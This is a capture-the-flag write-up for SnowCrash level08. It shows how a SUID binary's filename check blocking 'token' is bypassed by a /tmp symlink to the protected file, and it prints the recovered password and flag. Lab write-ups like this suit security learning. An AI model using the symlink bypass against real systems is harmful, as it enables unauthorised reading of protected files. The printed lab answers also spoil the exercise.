# Level08

```c
level08@SnowCrash:~$ ls -la
total 28
dr-xr-x---+ 1 level08 level08  140 Mar  5  2016 .
d--x--x--x  1 root    users    340 Aug 30  2015 ..
-r-x------  1 level08 level08  220 Apr  3  2012 .bash_logout
-r-x------  1 level08 level08 3518 Aug 30  2015 .bashrc
-rwsr-s---+ 1 flag08  level08 8617 Mar  5  2016 level08
-r-x------  1 level08 level08  675 Apr  3  2012 .profile
-rw-------  1 flag08  flag08    26 Mar  5  2016 token
```
There are a binary 'level08' and a file token both set with SUID.\
We try to execute the binary alone first:
```
level08@SnowCrash:~$ ./level08 
./level08 [file to read]
```
We need to pass a file to read as parameter, so we try to execute it with the 'token' file:
```
level08@SnowCrash:~$ ./level08 token 
You may not access 'token'
```	
The binary not let us access to this file so we take a look at the binary with the 'strings' command:
```
level08@SnowCrash:~$ strings level08
...
%s [file to read]
token
You may not access '%s'
Unable to open %s
Unable to read fd %d
...
```
Our feeling here is that the key word 'token' for a filename leads us to this print strings "You may not access 'token'". So we try to create a file in /tmp/ to see how the binary will behave:
```
level08@SnowCrash:~$ touch /tmp/test
level08@SnowCrash:~$ ls -la /tmp/test
-rw-rw-r-- 1 level08 level08 0 Feb 23 15:19 /tmp/test
level08@SnowCrash:~$ ./level08 /tmp/test
```
Nothing is printed when we passed /tmp/test as parameter, we try to change its name to 'token' to see how it will behave:
```
level08@SnowCrash:~$ mv /tmp/test /tmp/token
level08@SnowCrash:~$ ./level08 /tmp/token
You may not access '/tmp/token'
```
We see that the binary blocks us once again when 'token' is read in the filename.
```
level08@SnowCrash:~$ cat token
cat: token: Permission denied
```
We can't read or write this file, we try to do a command substitution in '/tmp/test':
```
level08@SnowCrash:~$ echo $(getflag) > /tmp/test
level08@SnowCrash:~$ ./level08 /tmp/test
Check flag.Here is your token : Nope there is no token here for you sorry. Try again :)
```
The flag isn't showned, so we need to find a way to pass the file 'token' as parameters, bypassing the filaname comparaison to 'token'.\
So, we create a symbolic link to this file:
> Soft links. A symbolic link, also referred to as a soft link, is a type of file that acts as a reference to another file or directory in the file system. It is comparable to a shortcut in the Windows operating system, as it allows you to access a file or directory from a different location without creating a copy of it. Symbolic links are useful for organizing files, as well as for making it easier to access frequently used files or directories. Unlike a hard link, a symbolic link can point to a file or directory on a different partition or filesystem.

```
level08@SnowCrash:~$ ln -s ~/token /tmp/flag08
level08@SnowCrash:~$ ls -la /tmp/flag08
lrwxrwxrwx 1 level08 level08 24 Feb 23 15:31 /tmp/flag08 -> /home/user/level08/token
```
And finally we can execute the binary with the symlink:
```
level08@SnowCrash:~$ ./level08 /tmp/flag08
quif5eloekouj29ke0vouxean
```
Here's our password to access to flag08 and find the flag for going to level09
```
level08@SnowCrash:~$ su flag08
Password: 
Don't forget to launch getflag !
flag08@SnowCrash:~$ getflag
Check flag.Here is your token : 25749xKZ8L7DkSCwJkT9dyv6f
```
